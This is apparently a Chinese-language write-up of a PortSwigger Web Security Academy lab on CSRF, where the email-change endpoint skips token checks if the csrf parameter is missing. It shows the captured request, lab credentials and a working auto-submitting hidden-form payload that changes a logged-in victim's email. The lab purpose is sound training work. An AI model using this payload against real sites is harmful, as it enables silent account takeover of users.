# CSRF where token validation depends on token being present - 缺失Token绕过 实战复现

## 🎯 1. 漏洞概述
> 修改邮箱接口 `/my-account/change-email` 在请求携带 `csrf` 参数时会校验 token 合法性；但后端采用“Fail-open”逻辑：当请求中完全不存在 `csrf` 参数时，直接跳过校验并放行。攻击者只需构造不含 `csrf` 字段的跨站 POST 表单，即可在受害者已登录态下静默修改其邮箱。

## 🛠️ 2. 复现环境
- 靶场：PortSwigger Web Security Academy - `CSRF where token validation depends on token being present`
- 防御机制：仅当参数存在时校验 CSRF token；缺失参数则跳过
- 工具：Burp Suite Community（Repeater + Exploit Server）

## 🔍 3. 攻击面与测试过程
### 3.1 输入点
登录 `wiener:peter`，修改邮箱抓包：
```http
POST /my-account/change-email
Content-Type: application/x-www-form-urlencoded

email=xxx&csrf=<token>

Payload = <form action="https://<靶场ID>.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="hacked_notoken_001@evil-user.net">
</form>
<script>document.forms[0].submit();</script>
## 🔍 4.战果：
<img width="1917" height="518" alt="image" src="https://github.com/user-attachments/assets/5a9b50b0-da1e-4538-b148-d2702e45724f" />
